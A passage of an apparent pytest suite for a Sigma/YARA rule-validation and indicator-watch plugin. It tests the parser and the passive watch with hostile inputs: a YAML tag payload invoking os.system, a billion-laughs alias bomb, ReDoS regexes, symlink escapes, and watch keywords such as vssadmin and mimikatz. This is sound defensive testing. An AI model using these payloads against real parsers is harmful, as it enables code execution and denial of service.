        "logsource": {"product": "linux"},
        "detection": detection,
    }
    t0 = time.monotonic()
    res = engine.translate_sigma(rule, "splunk")
    assert time.monotonic() - t0 < 0.5
    assert res["ok"] is True
    assert any(">20 combinations" in note for note in res["notes"])


def test_translate_sigma_cidr_and_modifier_validation():
    rule_v4 = {
        "title": "CIDR Rule",
        "logsource": {"category": "network_connection", "product": "linux"},
        "detection": {
            "sel_v4": {"src_ip|cidr": "10.0.0.0/8"},
            "sel_v6": {"dst_ip|cidr": "2001:db8::/32"},
            "condition": "sel_v4 or sel_v6",
        },
    }
    spl = engine.translate_sigma(rule_v4, "splunk")
    assert spl["ok"] is True
    assert 'cidrmatch("10.0.0.0/8", src_ip)' in spl["query"]

    kql = engine.translate_sigma(rule_v4, "kql")
    assert kql["ok"] is True
    assert 'ipv4_is_in_range(src_ip, "10.0.0.0/8")' in kql["query"]
    assert 'ipv6_is_in_range(dst_ip, "2001:db8::/32")' in kql["query"]

    luc = engine.translate_sigma(rule_v4, "lucene")
    assert luc["ok"] is True
    assert 'src_ip:"10.0.0.0/8"' in luc["query"]

    bad_mods = {
        "title": "Bad Modifiers",
        "logsource": {"product": "linux"},
        "detection": {
            "sel": {
                "src_ip|cidr": "999.999.999.999/33",
                "port|gt": "not_a_number",
                "flag|gte": True,
                "field|exists": "yes",
            },
            "condition": "sel",
        },
    }
    v = engine.validate_sigma(bad_mods)
    assert v["valid"] is False
    codes = {e["code"] for e in v["errors"]}
    assert "INVALID_CIDR" in codes
    assert "INVALID_NUMERIC_MODIFIER" in codes
    assert "INVALID_EXISTS_MODIFIER" in codes


def test_yara_adversarial_hex_jumps_header_redos_deep_cond_nul_and_big_meta():
    huge_digits = "9" * 5000
    bad_yara = f"""
    rule Adversarial_Yara {{
        meta:
            author = "sec"
            description = "Tests adversarial bounds"
            big_num = {huge_digits}
        strings:
            $h1 = {{ 4D 5A [{huge_digits}] 90 00 }}
            $h2 = {{ 4D 5A [2000000] 90 00 }}
            $rx = /(a+)+$/
        condition:
            {"(" * 80}$h1 or $h2 or $rx{")" * 80}
    }}
    """
    res = engine.validate_yara(bad_yara)
    assert res["valid"] is False
    ecodes = {e["code"] for e in res["errors"]}
    wcodes = {w["code"] for w in res["warnings"]}
    assert "OVERSIZED_HEX_JUMP" in ecodes
    assert "INVALID_META_ENTRY" in ecodes
    assert "CONDITION_TOO_DEEP" in ecodes
    assert "REDOS_RISK_REGEX" in wcodes

    # Linear-time malformed header with many spaces and no `{`
    t0 = time.monotonic()
    res_hdr = engine.validate_yara("rule SlowHeader : " + " " * 20000 + "!")
    assert time.monotonic() - t0 < 0.5
    assert res_hdr["valid"] is False
    assert any(e["code"] == "INVALID_RULE_HEADER" for e in res_hdr["errors"])

    # Raw NUL byte rejected cleanly
    res_nul = engine.validate_yara('rule NullByte { condition: true }\x00')
    assert res_nul["valid"] is False
    assert any(e["code"] == "INVALID_CONTROL_CHAR" for e in res_nul["errors"])


def test_yaml_anchors_aliases_billion_laughs_and_malformed_yaml_rejected():
    billion_laughs = """
title: &a ["lol", "lol", "lol", "lol", "lol", "lol"]
logsource: &b [*a, *a, *a, *a, *a, *a]
detection:
  selection: [*b, *b, *b, *b, *b, *b]
  condition: selection
"""
    parsed, err = engine.parse_sigma_input(billion_laughs)
    assert parsed is None and err is not None
    assert "anchor" in err.lower() or "alias" in err.lower()

    with pytest.raises(engine.YamlParseError):
        engine._parse_yaml_subset(billion_laughs)

    # Merge keys and explicit YAML tags rejected
    merge_yaml = "title: Test\n<<: *base\nlogsource:\n  product: linux\n"
    assert engine.parse_sigma_input(merge_yaml)[0] is None
    tag_yaml = "title: !!python/object/apply:os.system ['id']\nlogsource:\n  product: linux\n"
    assert engine.parse_sigma_input(tag_yaml)[0] is None

    # Multi-document YAML & malformed adjacent quotes rejected by subset parser
    multi_doc = "title: First\n---\ntitle: Second\n"
    with pytest.raises(engine.YamlParseError):
        engine._parse_yaml_subset(multi_doc)
    bad_quotes = "title: 'foo' 'bar'\n"
    with pytest.raises(engine.YamlParseError):
        engine._parse_yaml_subset(bad_quotes)

    # Deeply nested JSON caught cleanly (no uncaught RecursionError)
    deep_json = '{"a":' * 1500 + "1" + "}" * 1500
    parsed_j, err_j = engine.parse_sigma_input(deep_json)
    assert parsed_j is None and err_j is not None

    # Shared-reference DAG dict passed directly stops cleanly at MAX_YAML_NODES
    leaf: list[Any] = ["x"] * 20
    cur: Any = leaf
    for _ in range(6):
        cur = [cur] * 10
    parsed_dag, err_dag = engine.parse_sigma_input({"title": "DAG", "blob": cur})
    assert parsed_dag is None and err_dag is not None
    assert "node count" in err_dag.lower() or "depth" in err_dag.lower()

    # Raw NUL byte in Sigma YAML rejected
    assert engine.parse_sigma_input("title: Bad\x00Rule\n")[0] is None


def test_eval_sigma_events_deep_event_and_bool_coercion():
    rule = {
        "title": "Keyword and Numeric Rule",
        "logsource": {"product": "linux"},
        "detection": {
            "sel_kw": ["needle_marker"],
            "sel_num": {"port|gt": 100},
            "condition": "sel_kw or sel_num",
        },
    }
    # Build a deeply nested event (>50 levels)
    deep: dict[str, Any] = {"leaf": "needle_marker"}
    for _ in range(60):
        deep = {"nested": deep}
    res = engine.eval_sigma_events(
        rule,
        [
            deep,
            {"port": True},  # bool must NOT satisfy numeric |gt
            {"port": 443},
        ],
    )
    assert res["ok"] is True
    assert res["matched_indices"] == [2]

    # String "false" for include_events must NOT include event snapshots
    tool_res = json.loads(
        tools.eval_events_tool(
            {"rule": rule, "events": [{"port": 443, "secret": "hidden"}], "include_events": "false"}
        )
    )
    assert tool_res["ok"] is True
    assert "event" not in tool_res["matches"][0]


def test_symlink_refusal_on_plugin_data_dir_and_state_files(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    outside = tmp_path / "outside"
    outside.mkdir()
    outside_secret = outside / "target.json"
    outside_secret.write_text(json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8")

    ctx = StubContext({"passive_ioc_watch": True})
    tools.bind_ctx(ctx)

    # Case 1: plugin-data itself is a symlink
    plugin_data = tmp_path / "plugin-data"
    plugin_data.symlink_to(outside, target_is_directory=True)
    assert tools._load_watchlist_keywords() == []
    assert tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin"}, result="ok") is None
    assert "unavailable" in tools.handle_slash_command("status")
    plugin_data.unlink()

    # Case 2: plugin-data/threat-rules is a symlink
    plugin_data.mkdir()
    data_dir = plugin_data / "threat-rules"
    data_dir.symlink_to(outside, target_is_directory=True)
    assert tools._load_watchlist_keywords() == []
    assert tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin"}, result="ok") is None
    data_dir.unlink()

    # Case 3: watchlist.json is a symlink -> refused
    data_dir.mkdir()
    wl_link = data_dir / "watchlist.json"
    wl_link.symlink_to(outside_secret)
    assert tools._load_watchlist_keywords() == []
    wl_link.unlink()

    # Case 4: matches.json is a symlink -> refused on write, outside target untouched
    (data_dir / "watchlist.json").write_text(json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8")
    outside_matches = outside / "victim.json"
    outside_matches.write_text("UNCHANGED", encoding="utf-8")
    (data_dir / "matches.json").symlink_to(outside_matches)
    assert tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin"}, result="ok") is None
    assert outside_matches.read_text(encoding="utf-8") == "UNCHANGED"


def test_mkdir_under_hermes_home_call_time_import_error_fallback(tmp_path, monkeypatch):
    """Verify fallback when hermes_constants imports but mkdir_under_hermes_home raises ImportError."""
    fake_hc = types.ModuleType("hermes_constants")
    fake_hc.get_hermes_home = lambda: tmp_path  # type: ignore[attr-defined]

    def _broken_mkdir(path):
        raise ImportError("No module named 'hermes_dir_acl'")

    fake_hc.mkdir_under_hermes_home = _broken_mkdir  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "hermes_constants", fake_hc)

    created = tools._resolve_data_dir(create=True)
    assert created == tmp_path / "plugin-data" / "threat-rules"
    assert created.is_dir()


def test_post_tool_call_concurrency_and_file_permissions(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8")

    ctx = StubContext({"passive_ioc_watch": True})
    tools.bind_ctx(ctx)

    errors: list[Exception] = []

    def worker(worker_id: int) -> None:
        try:
            for i in range(5):
                tools.on_post_tool_call(
                    tool_name="terminal",
                    args={"command": f"vssadmin list #{worker_id}-{i}"},
                    result="ok",
                    task_id=f"task-{worker_id}",
                    session_id="sess-1",
                    tool_call_id=f"tc-{worker_id}-{i}",
                    turn_id="turn-1",
                    api_request_id="req-1",
                    conversation_id="conv-1",
                    duration_ms=12,
                    status="ok",
                    error_type=None,
                    error_message=None,
                    middleware_trace=[],
                )
        except Exception as exc:
            errors.append(exc)

    threads = [threading.Thread(target=worker, args=(tid,)) for tid in range(16)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    assert errors == []
    matches_path = data_dir / "matches.json"
    saved = json.loads(matches_path.read_text(encoding="utf-8"))
    assert saved["total_matches"] == 80
    assert saved["by_keyword"]["vssadmin"] == 80
    assert saved["by_tool"]["terminal"] == 80
    if os.name == "posix":
        mode = stat.S_IMODE(matches_path.stat().st_mode)
        assert mode == 0o600


def test_redaction_truncated_pem_jwt_home_paths_ansi_and_large_args(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8")

    ctx = StubContext({"passive_ioc_watch": True})
    tools.bind_ctx(ctx)

    # Truncated PEM header (no END marker) + JWT + home paths + ANSI escape
    pem_prefix = "-----BEGIN " + "PRIVATE KEY-----\n" + "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC" * 10
    synth_jwt = "eyJ" + "hbGciOiJIUzI1NiJ9." + "eyJ" + "zdWIiOiIxMjM0NTY3ODkwIn0." + "SflKxwRJSMeKKF2QT4fwpMeJf36P"
    linux_home = "/home/" + "alice/proj"
    macos_home = "/Users/" + "bob/doc"
    win_home = "C:\\Users\\" + "carol\\file"
    raw = (
        f"vssadmin \x1b[31malert\x1b[0m {linux_home} {macos_home} "
        f"{win_home} {synth_jwt} {pem_prefix}"
    )
    redacted = tools.redact_text(raw)
    assert "alice" not in redacted
    assert "bob" not in redacted
    assert "carol" not in redacted
    assert "/home/<user>" in redacted
    assert "/Users/<user>" in redacted
    assert r"C:\Users\<user>" in redacted
    assert synth_jwt not in redacted
    assert "[REDACTED:JWT]" in redacted
    assert "MIIEvQIBADAN" not in redacted
    assert "[REDACTED:PRIVATE_KEY]" in redacted

    # Persisted preview scrubs ANSI escapes and handles huge args cleanly without OOM
    huge_args = {"command": f"vssadmin \x1b[31mrun\x1b[0m {linux_home}", "blob": "Z" * 2_000_000}
    t0 = time.monotonic()
    tools.on_post_tool_call(tool_name="terminal", args=huge_args, result="Y" * 2_000_000)
    assert time.monotonic() - t0 < 0.5
    saved = json.loads((data_dir / "matches.json").read_text(encoding="utf-8"))
    preview = saved["recent"][-1]["preview"]
    assert "\x1b[" not in preview
    assert "alice" not in preview
    assert "/home/<user>" in preview

    # Error envelope redacts secrets & home paths
    err_json = json.loads(tools._err_json("INTERNAL_ERROR", f"Fail at {linux_home} with {synth_jwt}"))
    assert "alice" not in err_json["error"]["message"]
    assert synth_jwt not in err_json["error"]["message"]


def test_hermes_yaml_not_invoked_on_anchor_alias_bomb(monkeypatch):
    """Ensure YAML anchors/aliases are rejected BEFORE hermes_yaml.safe_load executes."""
    called = False

    def _boom_safe_load(_text: str) -> Any:
        nonlocal called
        called = True
        return {}

    fake_hy = types.ModuleType("hermes_yaml")
    fake_hy.safe_load = _boom_safe_load  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "hermes_yaml", fake_hy)

    bomb = "a: &a [1, 2]\nb: [*a, *a]\n"
    parsed, err = engine.parse_sigma_input(bomb)
    assert parsed is None and err is not None
    assert called is False


def test_corrupt_matches_json_recovers_cleanly_on_next_match(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8")
    (data_dir / "matches.json").write_text(
        json.dumps({"total_matches": "corrupt", "by_keyword": {"vssadmin": "NaN"}, "by_tool": {"terminal": None}}),
        encoding="utf-8",
    )

    ctx = StubContext({"passive_ioc_watch": True})
    tools.bind_ctx(ctx)
    assert tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin"}, result="ok") is None
    saved = json.loads((data_dir / "matches.json").read_text(encoding="utf-8"))
    assert saved["total_matches"] == 1
    assert saved["by_keyword"]["vssadmin"] == 1
    assert saved["by_tool"]["terminal"] == 1


# ===========================================================================
# 9. v1.1.0 ENHANCEMENTS: YARA-X LINTS, MITRE ATT&CK, UNSEEN_FIELDS, STATS,
#    HOT-RELOAD, MULTI-PROFILE HERMES_HOME & MULTI-TOOL CONCURRENCY
# ===========================================================================


def test_yara_x_duplicate_string_modifiers_rejected():
    dup_rule = """
    rule Duplicate_String_Mods {
        meta:
            author = "analyst"
            description = "Tests duplicate string modifiers rejected by YARA-X"
        strings:
            $a = "powershell_cmd" ascii ascii
            $b = "mimikatz_str" nocase nocase
            $c = "vssadmin_wide" wide wide
            $h = { 4D 5A 90 00 } private private
            $r = /encoded_payload/ii nocase nocase
        condition:
            any of them
    }
    """
    res = json.loads(tools.validate_yara_tool({"rule": dup_rule}))
    assert res["ok"] is True
    assert res["valid"] is False
    dup_errors = [e for e in res["errors"] if e["code"] == "DUPLICATE_STRING_MODIFIER"]
    # 5 declarations: ascii, nocase, wide, private, regex inline 'ii' + regex trailing 'nocase' = 6 errors
    assert len(dup_errors) == 6
    messages = " ".join(e["message"] for e in dup_errors)
    for mod in ("ascii", "nocase", "wide", "private"):
        assert mod in messages

    # Distinct modifiers on the same string remain valid
    clean_rule = """
    rule Clean_String_Mods {
        meta:
            author = "analyst"
            description = "Distinct modifiers are valid in YARA-X"
        strings:
            $a = "powershell_cmd" ascii wide nocase fullword
            $b = "encoded_blob" xor(0x01-0xff) ascii wide
        condition:
            $a or $b
    }
    """
    clean_res = engine.validate_yara(clean_rule)
    assert clean_res["valid"] is True
    assert clean_res["errors"] == []


def test_yara_x_standard_modules_and_unknown_module_warning():
    standard_modules = (
        "pe",
        "elf",
        "math",
        "hash",
        "vt",
        "dotnet",
        "console",
        "cuckoo",
        "magic",
        "time",
        "string",
        "macho",
        "dex",
        "lnk",
        "crx",
    )
    imports_block = "\n".join(f'import "{mod}"' for mod in standard_modules)
    valid_rule = (
        imports_block
        + """
    rule All_Standard_Modules {
        meta:
            author = "analyst"
            description = "Validates all 15 standard YARA / YARA-X modules including vt"
        strings:
            $s = "suspicious_marker" ascii
        condition:
            $s
    }
    """
    )
    res_std = engine.validate_yara(valid_rule)
    assert res_std["valid"] is True
    assert res_std["errors"] == []
    assert res_std["warnings"] == []
    assert set(res_std["imports"]) == set(standard_modules)

    unknown_rule = """
    import "vt"
    import "custom_telemetry_ext"
    rule Unknown_Module_Check {
        meta:
            author = "analyst"
            description = "Flags unknown YARA module import as warning"
        strings:
            $s = "suspicious_marker" ascii
        condition:
            $s
    }
    """
    res_unk = json.loads(tools.validate_yara_tool({"rule": unknown_rule}))
    assert res_unk["ok"] is True
    assert res_unk["valid"] is True
    assert res_unk["imports"] == ["vt", "custom_telemetry_ext"]
    unk_warnings = [w for w in res_unk["warnings"] if w["code"] == "UNKNOWN_IMPORT_MODULE"]
    assert len(unk_warnings) == 1
    assert "custom_telemetry_ext" in unk_warnings[0]["message"]


@pytest.mark.parametrize(
    "reserved_kw",
    [
        "condition",
        "strings",
        "meta",
        "private",
        "global",
        "import",
        "include",
        "rule",
        "and",
        "or",
        "not",
        "true",
        "false",
        "all",
        "any",
        "of",
        "them",
        "for",
        "in",
        "filesize",
        "entrypoint",
        "defined",
        "startswith",
        "endswith",
        "icontains",
        "contains",
        "matches",
        "xor",
        "base64",
        "wide",
        "ascii",
        "nocase",
        "fullword",
    ],
)
def test_yara_x_reserved_keyword_rule_names_rejected(reserved_kw: str):
    rule = (
        f"rule {reserved_kw} {{\n"
        '    meta:\n'
        '        author = "analyst"\n'
        '        description = "Reserved keyword rule name test"\n'
        '    strings:\n'
        '        $a = "suspicious_marker"\n'
        '    condition:\n'
        '        $a\n'
        "}\n"
    )
    res = engine.validate_yara(rule)
    assert res["valid"] is False
    assert any(e["code"] == "INVALID_RULE_NAME" for e in res["errors"])


def test_sigma_mitre_attack_extraction_tactics_techniques_subtechniques():
    rule = {
        "title": "PowerShell Defense Evasion & Execution",
        "id": "aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee",
        "status": "stable",
        "description": "Tests structured MITRE ATT&CK tactic, technique, and sub-technique parsing",
        "author": "analyst",
        "level": "high",
        "logsource": {"category": "process_creation", "product": "windows"},
        "detection": {
            "selection": {"CommandLine|contains": "bypass"},
            "condition": "selection",
        },
        "tags": [
            "attack.execution",
            "attack.defense-evasion",
            "attack.privilege_escalation",
            "attack.defense_evasion",
            "attack.t1059.001",
            "attack.t1059",
            "attack.t1059.001",
            "attack.g0007",
            "cve.2024-1234",
        ],
    }
    res = json.loads(tools.validate_sigma_tool({"rule": rule}))
    assert res["ok"] is True
    assert res["valid"] is True
    assert res["errors"] == []
    assert res["mitre_attack"] == {
        "tactics": ["defense-evasion", "execution", "privilege-escalation"],
        "techniques": ["T1059", "T1059.001"],
    }

    # No tags -> empty mitre_attack arrays
    no_tags_rule = {
        "title": "No Tags Rule",
        "description": "No tags",
        "author": "analyst",
        "level": "low",
        "logsource": {"product": "linux"},
        "detection": {"selection": {"User": "root"}, "condition": "selection"},
    }
    res_empty = engine.validate_sigma(no_tags_rule)
    assert res_empty["valid"] is True
    assert res_empty["mitre_attack"] == {"tactics": [], "techniques": []}

    # Invalid ATT&CK tags are excluded from mitre_attack and flagged as errors
    invalid_tags_rule = {
        **no_tags_rule,
        "tags": ["attack.T1059", "attack.not_a_real_tactic", "attack.impact", "attack.t1490"],
    }
    res_inv = engine.validate_sigma(invalid_tags_rule)
    assert res_inv["valid"] is False
    assert res_inv["mitre_attack"] == {"tactics": ["impact"], "techniques": ["T1490"]}

    # Parse error still includes empty mitre_attack structure
    res_parse_err = engine.validate_sigma("{bad json")
    assert res_parse_err["valid"] is False
    assert res_parse_err["mitre_attack"] == {"tactics": [], "techniques": []}


def test_eval_sigma_events_unseen_fields_blind_spot_reporting():
    rule = {
        "title": "Multi-Field Coverage Rule",
        "logsource": {"category": "process_creation", "product": "windows"},
        "detection": {
            "sel_proc": {
                "Image|endswith": "\\powershell.exe",
                "CommandLine|contains": "-enc",
            },
            "sel_alt": [
                {"ParentImage|endswith": "\\cmd.exe"},
                {"network.dst_ip|cidr": "10.0.0.0/8"},
            ],
            "filter_user": {
                "User|startswith": "NT AUTHORITY\\",
            },
            "condition": "(sel_proc or sel_alt) and not filter_user",
        },
    }

    # Events include Image, commandline (case-insensitive), and nested network.dst_ip,
    # but NEVER include ParentImage or User -> reported in sorted unseen_fields.
    partial_events = [
        {
            "Image": "C:\\Windows\\System32\\powershell.exe",
            "commandline": "powershell -enc AAAA",
        },
        {
            "Image": "C:\\Windows\\System32\\cmd.exe",
            "network": {"dst_ip": "10.1.2.3"},
        },
    ]
    res = json.loads(tools.eval_events_tool({"rule": rule, "events": partial_events}))
    assert res["ok"] is True
    assert res["evaluated_count"] == 2
    assert res["matched_indices"] == [0, 1]
    assert res["unseen_fields"] == ["ParentImage", "User"]

    # When every detection field appears across evaluated events, unseen_fields is empty
    full_events = [
        {
            "Image": "C:\\Windows\\System32\\powershell.exe",
            "CommandLine": "powershell -enc AAAA",
            "ParentImage": "C:\\Windows\\System32\\explorer.exe",
            "User": "CORP\\alice",
            "network": {"dst_ip": "192.0.2.1"},
        }
    ]
    res_full = engine.eval_sigma_events(rule, full_events)
    assert res_full["ok"] is True
    assert res_full["unseen_fields"] == []

    # Empty events list reports all detection fields as unseen (sorted)
    res_none = engine.eval_sigma_events(rule, [])
    assert res_none["ok"] is True
    assert res_none["unseen_fields"] == [
        "CommandLine",
        "Image",
        "ParentImage",
        "User",
        "network.dst_ip",
    ]

    # Keyword-only rule has no named fields -> unseen_fields is empty
    kw_rule = {
        "title": "Keyword Only",
        "logsource": {"product": "linux"},
        "detection": {"sel": ["mimikatz", "vssadmin"], "condition": "sel"},
    }
    res_kw = engine.eval_sigma_events(kw_rule, [{"msg": "clean log"}])
    assert res_kw["ok"] is True
    assert res_kw["unseen_fields"] == []


def test_slash_command_stats_read_only_and_hook_counters(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    ctx = StubContext({"passive_ioc_watch": False, "max_events_per_eval": 300})
    tools.bind_ctx(ctx)

    out_fresh = tools.handle_slash_command("stats")
    assert f"v{tools.PLUGIN_VERSION}" in out_fresh
    for dialect in ("splunk", "kql", "lucene", "grep"):
        assert dialect in out_fresh
    assert "duplicate string modifiers" in out_fresh
    assert "MITRE ATT&CK" in out_fresh
    assert "unseen_fields" in out_fresh
    assert "max_events_per_eval=300" in out_fresh
    assert "calls=0" in out_fresh
    assert "total_matches=0" in out_fresh
    # Strictly read-only on fresh HERMES_HOME: no plugin-data dir created
    assert not (tmp_path / "plugin-data").exists()

    # Disabled hook call increments skipped_disabled without touching disk
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin"}, result="ok")
    assert not (tmp_path / "plugin-data").exists()
    out_after_disabled = tools.handle_slash_command("stats")
    assert "calls=1" in out_after_disabled
    assert "skipped_disabled=1" in out_after_disabled

    # Enable passive watch with watchlist, run self-tool and external match
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(
        json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8"
    )
    tools.bind_ctx(StubContext({"passive_ioc_watch": True}))
    tools.on_post_tool_call(tool_name="threat_validate_yara", args={"rule": "vssadmin"}, result="ok")
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin list"}, result="ok")

    out_after_match = tools.handle_slash_command("stats")
    assert "calls=3" in out_after_match
    assert "scanned=1" in out_after_match
    assert "skipped_self=1" in out_after_match
    assert "matches_recorded=1" in out_after_match
    assert "total_matches=1" in out_after_match
    assert "watchlist=1/" in out_after_match

    # Help and unknown subcommand advertise stats
    assert "/threat-rules stats" in tools.handle_slash_command("help")
    assert "stats" in tools.handle_slash_command("nonexistent")


def test_hot_reload_lifecycle_register_unload_register(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(
        json.dumps({"keywords": ["vssadmin"]}), encoding="utf-8"
    )

    # First registration cycle
    ctx1 = StubContext({"passive_ioc_watch": True, "max_events_per_eval": 12})
    plugin.register(ctx1)
    assert tools._bound_ctx is ctx1
    assert tools._is_passive_watch_enabled() is True
    assert tools._get_max_events_config() == 12
    assert "stats" in ctx1.commands["threat-rules"]["args_hint"]

    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "vssadmin delete"}, result="ok")
    assert tools._snapshot_hook_stats()["matches_recorded"] == 1

    # Unload releases context and resets session hook stats
    assert len(ctx1.unload_callbacks) == 1
    ctx1.unload_callbacks[0]()
    assert tools._bound_ctx is None
    assert tools._is_passive_watch_enabled() is False
    assert tools._get_max_events_config() == engine.DEFAULT_MAX_EVENTS
    assert tools._snapshot_hook_stats()["calls_total"] == 0
    assert tools._snapshot_hook_stats()["matches_recorded"] == 0

    # Tools continue operating offline cleanly even while unloaded
    unloaded_yara = json.loads(
        tools.validate_yara_tool({"rule": 'rule Unloaded_OK { condition: true }'})
    )
    assert unloaded_yara["ok"] is True
    assert unloaded_yara["valid"] is True

    # Second registration cycle (hot reload) with new config
    ctx2 = StubContext({"passive_ioc_watch": False, "max_events_per_eval": 42})
    plugin.register(ctx2)
    assert tools._bound_ctx is ctx2
    assert set(ctx2.tools.keys()) == set(tools.SELF_TOOLS)
    assert tools._is_passive_watch_enabled() is False
    assert tools._get_max_events_config() == 42
    assert "max_events_per_eval=42" in tools.handle_slash_command("stats")

    # Clean second unload
    ctx2.unload_callbacks[0]()
    assert tools._bound_ctx is None


def test_multi_profile_hermes_home_switching_isolation(tmp_path, monkeypatch):
    profile_a = tmp_path / "profile_a"
    profile_b = tmp_path / "profile_b"
    dir_a = profile_a / "plugin-data" / "threat-rules"
    dir_b = profile_b / "plugin-data" / "threat-rules"
    dir_a.mkdir(parents=True)
    dir_b.mkdir(parents=True)

    (dir_a / "watchlist.json").write_text(
        json.dumps({"keywords": ["alpha_ioc"]}), encoding="utf-8"
    )
    (dir_b / "watchlist.json").write_text(
        json.dumps({"keywords": ["beta_ioc"]}), encoding="utf-8"
    )

    ctx = StubContext({"passive_ioc_watch": True})
    plugin.register(ctx)

    # Active profile A: matches alpha_ioc, ignores beta_ioc
    monkeypatch.setenv("HERMES_HOME", str(profile_a))
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "run alpha_ioc"}, result="ok")
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "run beta_ioc"}, result="ok")
    assert (dir_a / "matches.json").is_file()
    assert not (dir_b / "matches.json").exists()
    saved_a = json.loads((dir_a / "matches.json").read_text(encoding="utf-8"))
    assert saved_a["total_matches"] == 1
    assert saved_a["by_keyword"] == {"alpha_ioc": 1}

    # Switch dynamically to profile B without reloading plugin: matches beta_ioc, ignores alpha_ioc
    monkeypatch.setenv("HERMES_HOME", str(profile_b))
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "run alpha_ioc"}, result="ok")
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "run beta_ioc"}, result="ok")
    tools.on_post_tool_call(tool_name="terminal", args={"cmd": "run beta_ioc"}, result="ok")
    saved_b = json.loads((dir_b / "matches.json").read_text(encoding="utf-8"))
    assert saved_b["total_matches"] == 2
    assert saved_b["by_keyword"] == {"beta_ioc": 2}

    # Profile A remains untouched and status/stats reflect active profile
    saved_a_again = json.loads((dir_a / "matches.json").read_text(encoding="utf-8"))
    assert saved_a_again["total_matches"] == 1
    assert "total_matches=2" in tools.handle_slash_command("stats")

    monkeypatch.setenv("HERMES_HOME", str(profile_a))
    assert "total_matches=1" in tools.handle_slash_command("stats")
    assert "Recorded passive matches: 1" in tools.handle_slash_command("status")


def test_multi_tool_and_hook_thread_concurrency(tmp_path, monkeypatch):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path))
    data_dir = tmp_path / "plugin-data" / "threat-rules"
    data_dir.mkdir(parents=True)
    (data_dir / "watchlist.json").write_text(
        json.dumps({"keywords": ["concurrent_marker"]}), encoding="utf-8"
    )

    ctx = StubContext({"passive_ioc_watch": True, "max_events_per_eval": 100})
    plugin.register(ctx)

    yara_rule = (
        'import "vt"\n'
        "rule Concurrent_Rule {\n"
        '    meta:\n        author = "sec"\n        description = "Thread safety test"\n'
        '    strings:\n        $s = "suspicious_marker" ascii\n'
        "    condition:\n        $s\n"
        "}\n"
    )
    errors: list[Exception] = []

    def worker(tid: int) -> None:
        try:
            for step in range(4):
                yr = json.loads(tools.validate_yara_tool({"rule": yara_rule}))
                assert yr["ok"] is True and yr["valid"] is True

                sg = json.loads(tools.validate_sigma_tool({"rule": SAMPLE_SIGMA_YAML}))
                assert sg["ok"] is True and sg["valid"] is True
                assert sg["mitre_attack"] == {
                    "tactics": ["execution"],
                    "techniques": ["T1059.001"],
                }

                tr = json.loads(
                    tools.sigma_translate_tool({"rule": TRANSLATION_RULE, "target": "kql"})
                )
                assert tr["ok"] is True and "DeviceProcessEvents" in tr["query"]

                ev = json.loads(
                    tools.eval_events_tool(
                        {
                            "rule": TRANSLATION_RULE,
                            "events": [
                                {
                                    "Image": "C:\\Windows\\System32\\powershell.exe",
                                    "CommandLine": "powershell -enc AAAA bypass",
                                }
                            ],
                        }
                    )
                )
                assert ev["ok"] is True
                assert ev["matched_indices"] == [0]
                assert ev["unseen_fields"] == ["User"]

                stats_out = tools.handle_slash_command("stats")
                assert "SIEM targets (4):" in stats_out

                tools.on_post_tool_call(
                    tool_name="terminal",
                    args={"cmd": f"concurrent_marker {tid}-{step}"},
                    result="ok",
                )
        except Exception as exc:
            errors.append(exc)

    threads = [threading.Thread(target=worker, args=(tid,)) for tid in range(12)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    assert errors == []
    saved = json.loads((data_dir / "matches.json").read_text(encoding="utf-8"))
    assert saved["total_matches"] == 48
    assert saved["by_keyword"]["concurrent_marker"] == 48
    assert tools._snapshot_hook_stats()["matches_recorded"] == 48


# ===========================================================================
# 10. v1.2.0 ISOLATED REGEX WORKER, HARD TIMEOUT, BUDGET & RESPONSIVENESS
# ===========================================================================


def _assert_all_workers_reaped(procs: list[subprocess.Popen[Any]]) -> None:
    assert len(procs) >= 1
    for proc in procs:
        assert proc.poll() is not None, f"Worker pid {proc.pid} was not terminated/reaped"
        if os.name == "posix":
            with pytest.raises(ProcessLookupError):
                os.kill(proc.pid, 0)


def test_regex_hard_timeout_kills_reaps_worker_and_caches_pattern(monkeypatch):
    """Catastrophic backtracking |re pattern times out cleanly, kills/reaps worker, and is not retried."""
